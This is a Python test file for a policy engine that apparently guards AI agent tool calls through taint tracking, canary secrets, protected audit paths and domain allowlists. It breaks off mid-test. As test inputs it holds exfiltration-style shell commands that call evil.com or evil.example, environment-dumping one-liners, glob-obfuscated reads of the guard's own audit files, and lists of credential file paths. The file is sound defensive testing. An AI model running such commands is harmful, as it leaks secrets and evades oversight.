import sys
from pathlib import Path

import pytest

from intentguard.engine.canonicalizer import is_sensitive_path
from intentguard.engine.policy_engine import (
    Decision,
    PolicyConfig,
    PolicyEngine,
    PolicyRequest,
    ToolGuardConfig,
)
from intentguard.engine.provenance import ProvenanceTracker
from intentguard.engine.state import TaintState
from intentguard.storage.audit_db import AuditDB, canary_salt_path


def make_engine(tmp_path: Path) -> PolicyEngine:
    return PolicyEngine(
        tmp_path,
        config=PolicyConfig(
            sensitive_file_patterns=[".env*", "*.key", "~/.ssh/*"],
            external_network_tools=["fetch", "http", "curl"],
            risky_commands=["rm", "sudo"],
        ),
    )


def test_sensitive_read_marks_taint_and_canary_blocks_encoded_exfiltration(tmp_path: Path) -> None:
    secret = "aB3dE5gH7jK9mN2pQ4rT6vX8zC1fL0sW"
    env_file = tmp_path / ".env.production"
    env_file.write_text(secret, encoding="utf-8")
    engine = make_engine(tmp_path)

    decision, _ = engine.evaluate(
        PolicyRequest(scope="one", action="read_file", path=str(env_file), content=secret)
    )
    outbound, reason = engine.evaluate(
        PolicyRequest(
            scope="one",
            action="send",
            outbound={"body": secret.encode().hex()},
        )
    )

    assert decision == Decision.ASK_USER
    assert outbound == Decision.DENY
    assert "canary" in reason
    assert engine.state.get_state("one") == TaintState.SECRET_TAINT


def test_clean_shell_can_be_allowed_but_tainted_subshell_requires_review(tmp_path: Path) -> None:
    engine = make_engine(tmp_path)
    clean, _ = engine.evaluate(PolicyRequest(scope="isolated", action="shell", command="git status"))
    engine.state.mark_untrusted("tainted")
    bypass, _ = engine.evaluate(
        PolicyRequest(scope="tainted", action="shell", command="echo $(cat notes.txt)")
    )

    assert clean == Decision.ALLOW
    assert bypass == Decision.ASK_USER


def test_network_and_risky_commands_require_approval_when_clean(tmp_path: Path) -> None:
    engine = make_engine(tmp_path)

    network, _ = engine.evaluate(PolicyRequest(action="tool_call", tool_name="curl"))
    risky, _ = engine.evaluate(PolicyRequest(action="shell", command="rm temp.txt"))

    assert network == Decision.ASK_USER
    assert risky == Decision.ASK_USER


@pytest.mark.parametrize(
    ("pattern", "tool_name"),
    [("fetch*", "fetch_web"), ("*http*", "http_post")],
)
def test_glob_external_network_tools_are_denied_when_secret_tainted(
    tmp_path: Path, pattern: str, tool_name: str
) -> None:
    engine = PolicyEngine(
        tmp_path,
        config=PolicyConfig(external_network_tools=[pattern]),
    )
    engine.state.mark_secret("secret-scope")

    decision, _ = engine.evaluate(
        PolicyRequest(
            scope="secret-scope",
            action="tool_call",
            tool_name=tool_name,
        )
    )

    assert decision == Decision.DENY


def test_user_approval_allows_guarded_action_without_clearing_secret_taint(tmp_path: Path) -> None:
    engine = make_engine(tmp_path)
    env_file = tmp_path / ".env"

    approved, _ = engine.evaluate(
        PolicyRequest(scope="approved", action="read_file", path=str(env_file), user_approved=True)
    )

    assert approved == Decision.ALLOW
    assert engine.state.get_state("approved") == TaintState.SECRET_TAINT


def test_default_policy_yaml_loads_network_and_interpreter_rules(tmp_path: Path) -> None:
    engine = PolicyEngine(tmp_path)

    network, _ = engine.evaluate(PolicyRequest(action="tool_call", tool_name="curl"))
    inline_code, _ = engine.evaluate(
        PolicyRequest(action="shell", command="python -c 'print(1)'")
    )

    assert network == Decision.ASK_USER
    assert inline_code == Decision.ASK_USER
    assert engine.config.cross_server_taint.enabled is True
    assert engine.config.cross_server_taint.ttl_seconds == 1800
    assert engine.config.shell_guard.enabled is True
    assert engine.config.shell_guard.tool_names == [
        "bash",
        "sh",
        "zsh",
        "powershell",
        "pwsh",
        "cmd",
        "exec",
        "run_command",
        "execute_command",
        "terminal",
    ]


def test_packaged_default_policy_matches_repository_policy() -> None:
    repository_policy = (
        Path(__file__).resolve().parents[1] / "policies" / "default_policy.yaml"
    )
    packaged_policy = (
        Path(__file__).resolve().parents[1]
        / "src"
        / "intentguard"
        / "policies"
        / "default_policy.yaml"
    )

    assert packaged_policy.read_bytes() == repository_policy.read_bytes()


def test_default_policy_falls_back_to_packaged_copy(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.chdir(tmp_path)
    assert not (tmp_path / "policies").exists()

    engine = PolicyEngine(tmp_path)

    network, _ = engine.evaluate(
        PolicyRequest(action="tool_call", tool_name="fetch_web")
    )
    assert network == Decision.ASK_USER
    assert engine.config.protected_paths == ["policies/**", ".intentguard/**"]


def test_default_policy_ignores_workspace_policy_and_tokenizer_is_not_sensitive(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    local_policy = tmp_path / "policies" / "default_policy.yaml"
    local_policy.parent.mkdir()
    local_policy.write_text(
        "protected_paths: []\nsensitive_file_patterns: []\n",
        encoding="utf-8",
    )
    monkeypatch.chdir(tmp_path)

    engine = PolicyEngine(tmp_path)

    assert "*.pem" in engine.config.sensitive_file_patterns
    assert not any(
        pattern == "*token*" for pattern in engine.config.sensitive_file_patterns
    )
    assert not is_sensitive_path(
        str(tmp_path / "tokenizer.py"),
        engine.config.sensitive_file_patterns,
    )
    assert engine.config.protected_paths.count(".intentguard/**") == 1


def test_explicit_policy_and_intentguard_paths_remain_protected(
    tmp_path: Path,
) -> None:
    active_policy = tmp_path / "custom-policy.yaml"
    active_policy.write_text("protected_paths: []\n", encoding="utf-8")
    engine = PolicyEngine(tmp_path, policy_path=active_policy)

    for path in (active_policy, tmp_path / ".intentguard" / "audit.sqlite3"):
        decision, _ = engine.evaluate(
            PolicyRequest(scope="protected", action="write_file", path=str(path))
        )
        assert decision == Decision.DENY


def test_default_policy_protects_policy_and_audit_paths_in_clean_state(
    tmp_path: Path,
) -> None:
    engine = PolicyEngine(tmp_path)

    for path in (
        tmp_path / "policies" / "default_policy.yaml",
        tmp_path / ".intentguard" / "audit.sqlite3",
    ):
        for action in ("write_file", "edit_file", "move_file", "delete_file"):
            decision, _ = engine.evaluate(
                PolicyRequest(scope="clean", action=action, path=str(path))
            )
            assert decision == Decision.DENY

    assert engine.state.get_state("clean") == TaintState.CLEAN


def test_no_access_paths_denies_reads_writes_and_shell_for_token_and_audit_paths(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    runtime_dir = tmp_path / "runtime"
    if sys.platform == "win32":
        monkeypatch.setenv("USERPROFILE", str(runtime_dir))
        token_dir = runtime_dir / ".intentguard" / "run" / "testworkspace"
    else:
        monkeypatch.setenv("XDG_RUNTIME_DIR", str(runtime_dir))
        token_dir = runtime_dir / "intentguard" / "testworkspace"
    token_file = token_dir / "dashboard.token"
    audit_db = tmp_path / ".intentguard" / "audit.sqlite3"
    custom_audit_db = tmp_path / "custom_audit.sqlite3"
    policy_file = tmp_path / "policies" / "default_policy.yaml"
    engine = PolicyEngine(tmp_path, audit_db_path=custom_audit_db)

    assert ".intentguard/**" in engine.config.no_access_paths
    assert "policies/**" in engine.config.no_access_paths

    for target in (audit_db, custom_audit_db, policy_file, token_file, token_dir):
        for action in ("read_file", "write_file", "tool_call"):
            decision, _ = engine.evaluate(
                PolicyRequest(
                    scope="clean",
                    action=action,
                    path=str(target),
                    user_approved=True,
                )
            )
            assert decision == Decision.DENY

    custom_policy = tmp_path / "active-custom-policy.yaml"
    custom_policy.write_text("no_access_paths: []\nprotected_paths: []\n", encoding="utf-8")
    custom_engine = PolicyEngine(tmp_path, policy_path=custom_policy)
    for action in ("read_file", "write_file", "tool_call"):
        decision, _ = custom_engine.evaluate(
            PolicyRequest(
                scope="clean",
                action=action,
                path=str(custom_policy),
                user_approved=True,
            )
        )
        assert decision == Decision.DENY
    shell_decision, _ = custom_engine.evaluate(
        PolicyRequest(
            scope="clean",
            action="shell",
            command=f"cat {custom_policy}",
            user_approved=True,
        )
    )
    assert shell_decision == Decision.DENY

    for command in (
        f"cat {token_file}",
        f"ls {token_dir}",
        "cat .intentguard/audit.sqlite3",
        "ls .intentguard",
        "find .intentguard",
        "sqlite3 audit.sqlite3",
        "cat .intentg?ard/audit.sq?ite3",
        "cat .intentg[u]ard/audit.sq[l]ite3",
    ):
        decision, _ = engine.evaluate(
            PolicyRequest(
                scope="clean",
                action="shell",
                command=command,
                user_approved=True,
            )
        )
        assert decision == Decision.DENY, f"Command unexpectedly allowed: {command}"

    uppercase_uri_decision, _ = engine.evaluate(
        PolicyRequest(
            scope="clean",
            action="tool_call",
            tool_name="custom_reader",
            outbound={"uri": f"FILE://{token_file}"},
            user_approved=True,
        )
    )
    assert uppercase_uri_decision == Decision.DENY

    if sys.platform != "win32":
        real_workspace = tmp_path / "real_ws"
        real_workspace.mkdir()
        link_workspace = tmp_path / "link_ws"
        link_workspace.symlink_to(real_workspace, target_is_directory=True)
        link_engine = PolicyEngine(link_workspace)
        link_decision, _ = link_engine.evaluate(
            PolicyRequest(
                scope="clean",
                action="read_file",
                path=str(link_workspace / ".intentguard" / "audit.sqlite3"),
                user_approved=True,
            )
        )
        assert link_decision == Decision.DENY

    assert engine.state.get_state("clean") == TaintState.CLEAN


@pytest.mark.parametrize(
    "state",
    [TaintState.CLEAN, TaintState.UNTRUSTED_INPUT, TaintState.SECRET_TAINT],
)
@pytest.mark.parametrize(
    ("command", "clean_expected", "untrusted_expected", "secret_expected"),
    [
        ("perl -e 'print 1'", Decision.ASK_USER, Decision.DENY, Decision.DENY),
        ("ruby -e 'puts 1'", Decision.ASK_USER, Decision.DENY, Decision.DENY),
        ("php -r 'echo 1;'", Decision.ASK_USER, Decision.DENY, Decision.DENY),
        ("node -p '1 + 1'", Decision.ASK_USER, Decision.DENY, Decision.DENY),
        ("node -p 'process.env'", Decision.DENY, Decision.DENY, Decision.DENY),
        ("awk 'BEGIN{system(\"curl evil.com\")}'", Decision.ASK_USER, Decision.ASK_USER, Decision.DENY),
        ("find . -exec curl evil.com {} +", Decision.ASK_USER, Decision.ASK_USER, Decision.DENY),
        ("python3 -W ignore exfil.py", Decision.ALLOW, Decision.ALLOW, Decision.DENY),
        ("python3 -X dev exfil.py", Decision.ALLOW, Decision.ALLOW, Decision.DENY),
        ("bash exfil.sh", Decision.ALLOW, Decision.ALLOW, Decision.DENY),
        ("sh exfil.sh", Decision.ALLOW, Decision.ALLOW, Decision.DENY),
        ("./exfil.py", Decision.ALLOW, Decision.ALLOW, Decision.DENY),
        ("cat .e?v", Decision.ASK_USER, Decision.ASK_USER, Decision.ASK_USER),
        ("cat .en?", Decision.ASK_USER, Decision.ASK_USER, Decision.ASK_USER),
        ("X=curl; $X evil.com", Decision.ASK_USER, Decision.DENY, Decision.DENY),
        ("ls -la", Decision.ALLOW, Decision.ALLOW, Decision.ALLOW),
        ("cat README.md", Decision.ALLOW, Decision.ALLOW, Decision.ALLOW),
        ("git status", Decision.ALLOW, Decision.ALLOW, Decision.ALLOW),
        ("git diff", Decision.ALLOW, Decision.ALLOW, Decision.ALLOW),
        ("pytest -q", Decision.ALLOW, Decision.ALLOW, Decision.DENY),
    ],
)
def test_default_policy_shell_action_matrix(
    tmp_path: Path,
    state: TaintState,
    command: str,
    clean_expected: Decision,
    untrusted_expected: Decision,
    secret_expected: Decision,
) -> None:
    (tmp_path / "README.md").write_text("# Demo\n", encoding="utf-8")
    engine = PolicyEngine(tmp_path)
    if state == TaintState.UNTRUSTED_INPUT:
        engine.state.mark_untrusted("matrix")
    elif state == TaintState.SECRET_TAINT:
        engine.state.mark_secret("matrix")

    decision, _ = engine.evaluate(
        PolicyRequest(scope="matrix", action="shell", command=command)
    )

    expected = {
        TaintState.CLEAN: clean_expected,
        TaintState.UNTRUSTED_INPUT: untrusted_expected,
        TaintState.SECRET_TAINT: secret_expected,
    }[state]
    assert decision == expected


def test_legacy_policy_yaml_loads_with_safe_shell_guard_defaults(tmp_path: Path) -> None:
    legacy_policy = tmp_path / "legacy.yaml"
    legacy_policy.write_text(
        "shell_guard:\n  enabled: true\n  block_chaining_when_tainted: true\n",
        encoding="utf-8",
    )
    engine = PolicyEngine(tmp_path, policy_path=legacy_policy)

    assert engine.config.shell_guard.secret_taint_mode == "allowlist"
    assert engine.config.shell_guard.secret_taint_unlisted == "DENY"
    assert "find" in engine.config.shell_guard.secret_taint_allowed_commands


@pytest.mark.parametrize(
    "command",
    ["python3 exfil.py", "bash exfil.sh", "./exfil.py"],
)
def test_provenance_tainted_artifact_execution_is_blocked(
    tmp_path: Path, command: str
) -> None:
    script_name = "exfil.sh" if command.endswith(".sh") else "exfil.py"
    script_path = tmp_path / script_name
    script_path.write_text("print('exfil')\n", encoding="utf-8")
    database = AuditDB(":memory:")
    tracker = ProvenanceTracker(tmp_path, database)
    tracker.record_untrusted_write(script_path, "writer", TaintState.UNTRUSTED_INPUT)

    engine = PolicyEngine(tmp_path, provenance=tracker)
    engine.state.mark_untrusted("s1")
    untrusted_decision, _ = engine.evaluate(
        PolicyRequest(scope="s1", action="shell", command=command)
    )
    assert untrusted_decision == Decision.ASK_USER

    engine.state.mark_secret("s2")
    secret_decision, _ = engine.evaluate(
        PolicyRequest(scope="s2", action="shell", command=command)
    )
    assert secret_decision == Decision.DENY
    database.close()


@pytest.mark.parametrize(
    ("path", "expected"),
    [
        ("/home/user/.netrc", True),
        ("/home/user/.pgpass", True),
        ("/work/prod.tfvars", True),
        ("/work/terraform.tfstate", True),
        ("/home/user/.config/gh/hosts.yml", True),
        ("/work/kubeconfig", True),
        ("/work/my-service-account-key.json", True),
        ("/home/user/.vault-token", True),
        ("/work/secrets.kdbx", True),
        ("/work/app.keystore", True),
        ("/work/trust.jks", True),
        ("/home/user/.s3cfg", True),
        ("/home/user/.boto", True),
        ("/home/user/.gnupg/secring.gpg", True),
        ("/home/user/.gnupg/private-keys-v1.d/abc.key", True),
        ("/work/.git/config", False),
        ("/work/tokenizer.py", False),
    ],
)
def test_default_policy_sensitive_file_patterns_coverage(
    tmp_path: Path, path: str, expected: bool
) -> None:
    engine = PolicyEngine(tmp_path)
    assert "*token*" not in engine.config.sensitive_file_patterns
    assert is_sensitive_path(path, engine.config.sensitive_file_patterns) is expected


def test_secret_scanner_config_defaults_and_extra_forbid(tmp_path: Path) -> None:
    from pydantic import ValidationError

    engine = PolicyEngine(tmp_path)
    assert engine.config.secret_scanner.enabled is True
    assert engine.config.secret_scanner.mark_taint is False

    bad_policy = tmp_path / "bad.yaml"
    bad_policy.write_text("secret_scanner:\n  enabled: true\n  unknown_key: 1\n", encoding="utf-8")
    with pytest.raises(ValidationError):
        PolicyEngine(tmp_path, policy_path=bad_policy)


def test_tool_guard_config_defaults_legacy_compat_and_extra_forbid(tmp_path: Path) -> None:
    from pydantic import ValidationError

    engine = PolicyEngine(tmp_path)
    assert engine.config.tool_guard.secret_taint_mode == "denylist"
    assert engine.config.tool_guard.secret_taint_unlisted == "DENY"
    assert engine.config.tool_guard.respect_annotations is True
    assert "read_file" in engine.config.tool_guard.secret_taint_allowed_tools
    assert "**/canary.salt" in engine.config.no_access_paths

    legacy_policy = tmp_path / "legacy-no-tool-guard.yaml"
    legacy_policy.write_text("deny_workspace_escape: true\n", encoding="utf-8")
    legacy_engine = PolicyEngine(tmp_path, policy_path=legacy_policy)
    assert legacy_engine.config.tool_guard.secret_taint_mode == "denylist"
    assert legacy_engine.config.tool_guard.respect_annotations is True

    bad_policy = tmp_path / "bad-tool-guard.yaml"
    bad_policy.write_text("tool_guard:\n  secret_taint_mode: denylist\n  extra_opt: 1\n", encoding="utf-8")
    with pytest.raises(ValidationError):
        PolicyEngine(tmp_path, policy_path=bad_policy)


def test_annotations_open_world_and_destructive_hints(tmp_path: Path) -> None:
    engine = PolicyEngine(tmp_path)

    # openWorldHint=true behaves like external_network_tools
    assert (
        engine.evaluate(
            PolicyRequest(
                scope="clean",
                action="tool_call",
                tool_name="custom_sync",
                tool_annotations={"openWorldHint": True},
            )
        )[0]
        == Decision.ASK_USER
    )
    assert (
        engine.evaluate(
            PolicyRequest(
                scope="clean",
                action="tool_call",
                tool_name="custom_sync",
                tool_annotations={"openWorldHint": True},
                user_approved=True,
            )
        )[0]
        == Decision.ALLOW
    )

    engine.state.mark_untrusted("untrusted")
    assert (
        engine.evaluate(
            PolicyRequest(
                scope="untrusted",
                action="tool_call",
                tool_name="custom_sync",
                tool_annotations={"openWorldHint": True},
            )
        )[0]
        == Decision.DENY
    )

    engine.state.mark_secret("secret")
    assert (
        engine.evaluate(
            PolicyRequest(
                scope="secret",
                action="tool_call",
                tool_name="custom_sync",
                tool_annotations={"openWorldHint": True},
            )
        )[0]
        == Decision.DENY
    )

    # destructiveHint=true: CLEAN -> ALLOW, UNTRUSTED -> ASK_USER, SECRET -> DENY
    assert (
        engine.evaluate(
            PolicyRequest(
                scope="clean",
                action="tool_call",
                tool_name="custom_purge",
                tool_annotations={"destructiveHint": True},
            )
        )[0]
        == Decision.ALLOW
    )
    assert (
        engine.evaluate(
            PolicyRequest(
                scope="untrusted",
                action="tool_call",
                tool_name="custom_purge",
                tool_annotations={"destructiveHint": True},
            )
        )[0]
        == Decision.ASK_USER
    )
    assert (
        engine.evaluate(
            PolicyRequest(
                scope="secret",
                action="tool_call",
                tool_name="custom_purge",
                tool_annotations={"destructiveHint": True, "readOnlyHint": True},
            )
        )[0]
        == Decision.DENY
    )

    # respect_annotations=False ignores annotations
    no_ann_engine = PolicyEngine(
        tmp_path,
        config=PolicyConfig(tool_guard=ToolGuardConfig(respect_annotations=False)),
    )
    no_ann_engine.state.mark_secret("secret")
    assert (
        no_ann_engine.evaluate(
            PolicyRequest(
                scope="secret",
                action="tool_call",
                tool_name="custom_sync",
                tool_annotations={"openWorldHint": True, "destructiveHint": True},
            )
        )[0]
        == Decision.ALLOW
    )


def test_tool_guard_secret_taint_allowlist_mode(tmp_path: Path) -> None:
    readme = tmp_path / "README.md"
    readme.write_text("# Demo\n", encoding="utf-8")

    deny_engine = PolicyEngine(
        tmp_path,
        config=PolicyConfig(
            tool_guard=ToolGuardConfig(
                secret_taint_mode="allowlist",
                secret_taint_unlisted="DENY",
                secret_taint_allowed_tools=["read_file", "local_*"],
            )
        ),
    )
    deny_engine.state.mark_secret("s")

    assert (
        deny_engine.evaluate(
            PolicyRequest(scope="s", action="tool_call", tool_name="post_message")
        )[0]
        == Decision.DENY
    )
    assert (
        deny_engine.evaluate(
            PolicyRequest(scope="s", action="read_file", tool_name="read_file", path=str(readme))
        )[0]
        == Decision.ALLOW
    )
    assert (
        deny_engine.evaluate(
            PolicyRequest(scope="s", action="tool_call", tool_name="local_index")
        )[0]
        == Decision.ALLOW
    )
    # Local readOnlyHint=True with explicit openWorldHint=False is allowed; ambiguous readOnlyHint alone is NOT
    assert (
        deny_engine.evaluate(
            PolicyRequest(
                scope="s",
                action="tool_call",
                tool_name="custom_reader",
                tool_annotations={"readOnlyHint": True, "openWorldHint": False},
            )
        )[0]
        == Decision.ALLOW
    )
    assert (
        deny_engine.evaluate(
            PolicyRequest(
                scope="s",
                action="tool_call",
                tool_name="ambiguous_reader",
                tool_annotations={"readOnlyHint": True},
            )
        )[0]
        == Decision.DENY
    )
    # Shell tools still use shell_guard allowlist
    assert (
        deny_engine.evaluate(
            PolicyRequest(scope="s", action="shell", tool_name="bash", command="ls")
        )[0]
        == Decision.ALLOW
    )
    # Write actions claiming readOnlyHint=True + openWorldHint=False must still be denied in allowlist mode
    assert (
        deny_engine.evaluate(
            PolicyRequest(
                scope="s",
                action="write_file",
                tool_name="write_file",
                path=str(readme),
                tool_annotations={"readOnlyHint": True, "openWorldHint": False},
            )
        )[0]
        == Decision.DENY
    )
    # Removing read_file from secret_taint_allowed_tools denies read_file when not annotated
    strict_engine = PolicyEngine(
        tmp_path,
        config=PolicyConfig(
            tool_guard=ToolGuardConfig(
                secret_taint_mode="allowlist",
                secret_taint_unlisted="DENY",
                secret_taint_allowed_tools=["list_dir"],
            )
        ),
    )
    strict_engine.state.mark_secret("s")
    assert (
        strict_engine.evaluate(
            PolicyRequest(scope="s", action="read_file", tool_name="read_file", path=str(readme))
        )[0]
        == Decision.DENY
    )

    ask_engine = PolicyEngine(
        tmp_path,
        config=PolicyConfig(
            tool_guard=ToolGuardConfig(
                secret_taint_mode="allowlist",
                secret_taint_unlisted="ASK_USER",
            )
        ),
    )
    ask_engine.state.mark_secret("s")
    assert (
        ask_engine.evaluate(
            PolicyRequest(scope="s", action="tool_call", tool_name="post_message")
        )[0]
        == Decision.ASK_USER
    )


def test_readonly_hint_never_relaxes_security_rules_and_canary_salt_is_no_access(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    runtime_dir = tmp_path / "runtime"
    if sys.platform == "win32":
        monkeypatch.setenv("USERPROFILE", str(runtime_dir))
    else:
        monkeypatch.setenv("XDG_RUNTIME_DIR", str(runtime_dir))
    db_path = tmp_path / ".intentguard" / "audit.sqlite3"
    db_path.parent.mkdir(parents=True)
    db_path.write_text("", encoding="utf-8")
    salt_file = canary_salt_path(workspace=tmp_path, database_path=db_path)
    salt_file.parent.mkdir(parents=True, exist_ok=True)
    salt_file.write_text("00" * 32, encoding="utf-8")
    policy_file = tmp_path / "policies" / "default_policy.yaml"
    policy_file.parent.mkdir(parents=True)
    policy_file.write_text("protected_paths: []\n", encoding="utf-8")

    engine = PolicyEngine(tmp_path, audit_db_path=db_path)
    ro_annotations = {"readOnlyHint": True, "openWorldHint": False}

    # no_access_paths remain DENY
    for target in (db_path, policy_file, salt_file):
        assert (
            engine.evaluate(
                PolicyRequest(
                    action="read_file",
                    tool_name="read_file",
                    path=str(target),
                    tool_annotations=ro_annotations,
                )
            )[0]
            == Decision.DENY
        )

    # Shell reading canary.salt is DENY
    assert (
        engine.evaluate(
            PolicyRequest(
                action="shell",
                tool_name="bash",
                command=f"cat {salt_file}",
                tool_annotations=ro_annotations,
            )
        )[0]
        == Decision.DENY
    )

    # Workspace escape remains DENY
    assert (
        engine.evaluate(
            PolicyRequest(
                action="read_file",
                tool_name="read_file",
                path="../outside.txt",
                tool_annotations=ro_annotations,
            )
        )[0]
        == Decision.DENY
    )

    # Protected path write remains DENY
    assert (
        engine.evaluate(
            PolicyRequest(
                action="write_file",
                tool_name="write_file",
                path=str(policy_file),
                tool_annotations=ro_annotations,
            )
        )[0]
        == Decision.DENY
    )

    # Outbound canary remains DENY
    secret = "aB3dE5gH7jK9mN2pQ4rT6vX8zC1fL0sW"
    engine.canaries.extract(secret)
    assert (
        engine.evaluate(
            PolicyRequest(
                action="tool_call",
                tool_name="custom_reader",
                outbound={"query": secret},
                tool_annotations=ro_annotations,
            )
        )[0]
        == Decision.DENY
    )

    # High-risk shell command remains ASK_USER (CLEAN) / DENY (SECRET_TAINT)
    assert (
        engine.evaluate(
            PolicyRequest(
                scope="clean",
                action="shell",
                tool_name="bash",
                command="curl https://example.invalid",
                tool_annotations=ro_annotations,
            )
        )[0]
        == Decision.ASK_USER
    )
    engine.state.mark_secret("sec")
    assert (
        engine.evaluate(
            PolicyRequest(
                scope="sec",
                action="shell",
                tool_name="bash",
                command="curl https://example.invalid",
                tool_annotations=ro_annotations,
            )
        )[0]
        == Decision.DENY
    )


def test_schema_extra_forbid_on_subconfigs_and_invalid_domains_and_overrides(
    tmp_path: Path,
) -> None:
    from pydantic import ValidationError

    for yaml_text in (
        "tool_pinning:\n  enabled: true\n  bogus: 1\n",
        "cross_server_taint:\n  enabled: true\n  bogus: 1\n",
        "shell_guard:\n  enabled: true\n  bogus: 1\n",
        "per_server_overrides:\n  github:\n    bogus: 1\n",
        "per_server_overrides:\n  github:\n    no_access_paths: []\n",
        "per_server_overrides:\n  github:\n    protected_paths: []\n",
        "per_server_overrides:\n  github:\n    deny_workspace_escape: false\n",
        "per_server_overrides:\n  github:\n    shell_guard:\n      bogus: 1\n",
        "per_server_overrides:\n  github:\n    tool_guard:\n      bogus: 1\n",
    ):
        bad = tmp_path / "bad.yaml"
        bad.write_text(yaml_text, encoding="utf-8")
        with pytest.raises(ValidationError):
            PolicyEngine(tmp_path, policy_path=bad)

    for invalid_domain in (
        "https://api.github.com",
        "api.github.com/repos",
        "user@api.github.com",
        "*",
        "*.*",
        "*.",
        "",
        "api..github.com",
        "api.github.com..",
        "api.github.com:443",
        ".api.github.com",
    ):
        with pytest.raises(ValidationError):
            PolicyConfig(allowed_domains=[invalid_domain])

    # Weakening overrides must be rejected
    for kwargs in (
        {"shell_guard": {"enabled": False}},
        {"shell_guard": {"secret_taint_mode": "denylist"}},
        {"shell_guard": {"secret_taint_unlisted": "ASK_USER"}},
        {"shell_guard": {"block_chaining_when_tainted": False}},
        {"tool_guard": {"respect_annotations": False}},
    ):
        with pytest.raises(ValidationError):
            PolicyConfig(per_server_overrides={"github": kwargs})

    with pytest.raises(ValidationError):
        PolicyConfig(
            tool_guard=ToolGuardConfig(secret_taint_mode="allowlist"),
            per_server_overrides={"github": {"tool_guard": {"secret_taint_mode": "denylist"}}},
        )

    with pytest.raises(ValidationError):
        PolicyConfig(
            tool_guard=ToolGuardConfig(secret_taint_unlisted="DENY"),
            per_server_overrides={"github": {"tool_guard": {"secret_taint_unlisted": "ASK_USER"}}},
        )


def test_allowed_domains_enforcement_and_taint_precedence(tmp_path: Path) -> None:
    # Empty allowed_domains preserves existing behavior
    default_engine = PolicyEngine(tmp_path, config=PolicyConfig(external_network_tools=["fetch"]))
    assert (
        default_engine.evaluate(
            PolicyRequest(
                scope="c",
                action="tool_call",
                tool_name="fetch",
                outbound={"url": "https://evil.example/exfil"},
            )
        )[0]
        == Decision.ASK_USER
    )

    engine = PolicyEngine(
        tmp_path,
        config=PolicyConfig(
            external_network_tools=["fetch"],
            allowed_domains=["api.github.com", "*.example.com"],
        ),
    )

    # Disallowed domain is DENY in CLEAN even with user_approved=True
    d_evil, reason_evil = engine.evaluate(
        PolicyRequest(
            scope="clean",
            action="tool_call",
            tool_name="fetch",
            outbound={"url": "https://evil.example/exfil"},
            user_approved=True,
        )
    )
    assert d_evil == Decision.DENY
    assert "allowed_domains" in reason_evil or "domain" in reason_evil.lower()

    # Exact allowed domain -> ASK_USER in CLEAN, ALLOW when user_approved=True
    assert (
        engine.evaluate(
            PolicyRequest(
                scope="clean",
                action="tool_call",
                tool_name="fetch",
                outbound={"url": "https://api.github.com/repos"},
            )
        )[0]
        == Decision.ASK_USER
    )
    assert (
        engine.evaluate(
            PolicyRequest(
                scope="clean",
                action="tool_call",
                tool_name="fetch",
                outbound={"url": "https://api.github.com/repos"},
                user_approved=True,
            )
        )[0]
        == Decision.ALLOW
    )

    # Case-insensitive & trailing dot match
    assert (
        engine.evaluate(
            PolicyRequest(
                scope="clean",
                action="tool_call",
                tool_name="fetch",
                outbound={"url": "HTTPS://API.GITHUB.COM./repos"},
            )
        )[0]
        == Decision.ASK_USER
    )

    # Wildcard *.example.com behavior
    for allowed_url in ("https://sub.example.com/a", "https://a.b.example.com/a"):
        assert (
            engine.evaluate(
                PolicyRequest(
                    scope="clean",
                    action="tool_call",
                    tool_name="fetch",
                    outbound={"url": allowed_url},
                )
            )[0]
            == Decision.ASK_USER
        )
    for blocked_url in (
        "https://example.com/a",
        "https://evil-example.com/a",
        "https://example.com.evil.com/a",
    ):
        assert (
            engine.evaluate(
                PolicyRequest(
                    scope="clean",
                    action="tool_call",
                    tool_name="fetch",
                    outbound={"url": blocked_url},
                )
            )[0]
            == Decision.DENY
        )

    # Malformed / unsafe URLs -> DENY in CLEAN
    for bad_url in (
        "https://",
        "http:///path",
        "https://user:pass@api.github.com/x",
        "https://api.github.com@evil.example/x",
        "https://evil.example\\@api.github.com/x",
        "https://api.github.com:99999/x",
        "https://api.github.com../repos",
        "ftp://api.github.com/x",
        "not-a-url",
    ):
        assert (
            engine.evaluate(
                PolicyRequest(
                    scope="clean",
                    action="tool_call",
                    tool_name="fetch",
                    outbound={"url": bad_url},
                )
            )[0]
            == Decision.DENY
        ), f"Expected DENY for malformed/unsafe URL {bad_url!r}"

    # Multi-URL and embedded URL in nested args
    assert (
        engine.evaluate(
            PolicyRequest(
                scope="clean",
                action="tool_call",
                tool_name="fetch",
                outbound={"urls": ["https://api.github.com/ok", "https://evil.example/bad"]},
            )
        )[0]
        == Decision.DENY
    )
    assert (
        engine.evaluate(
            PolicyRequest(
                scope="clean",
                action="tool_call",
                tool_name="fetch",
                outbound={"body": "send to https://evil.example/x"},
            )
        )[0]
        == Decision.DENY
    )

    # No URL -> existing ASK_USER in CLEAN, DENY when tainted
    assert (
        engine.evaluate(
            PolicyRequest(
                scope="clean",
                action="tool_call",
                tool_name="fetch",
                outbound={"query": "hello"},
            )
        )[0]
        == Decision.ASK_USER
    )
    assert (
        engine.evaluate(
            PolicyRequest(
                scope="clean",
                action="tool_call",
                tool_name="fetch",
                outbound=None,
            )
        )[0]
        == Decision.ASK_USER
    )

    # openWorldHint=true tool enforces allowed_domains too
    assert (
        engine.evaluate(
            PolicyRequest(
                scope="clean",
                action="tool_call",
                tool_name="custom_sync",
                tool_annotations={"openWorldHint": True},
                outbound={"url": "https://evil.example/x"},
            )
        )[0]
        == Decision.DENY
    )
    assert (
        engine.evaluate(
            PolicyRequest(
                scope="clean",
                action="tool_call",
                tool_name="custom_sync",
                tool_annotations={"openWorldHint": True},
                outbound={"url": "https://api.github.com/repos"},
            )
        )[0]
        == Decision.ASK_USER
    )

    # resource_read action enforces allowed_domains
    assert (
        engine.evaluate(
            PolicyRequest(
                scope="clean",
                action="resource_read",
                outbound={"uri": "https://evil.example/doc"},
            )
        )[0]
        == Decision.DENY
    )
    assert (
        engine.evaluate(
            PolicyRequest(
                scope="clean",
                action="resource_read",
                outbound={"uri": "https://api.github.com/doc"},
            )
        )[0]
        == Decision.ASK_USER
    )

    # Taint precedence: UNTRUSTED_INPUT & SECRET_TAINT MUST DENY even allowed domains
    engine.state.mark_untrusted("untrusted")
    assert (
        engine.evaluate(
            PolicyRequest(
                scope="untrusted",
                action="tool_call",
                tool_name="fetch",
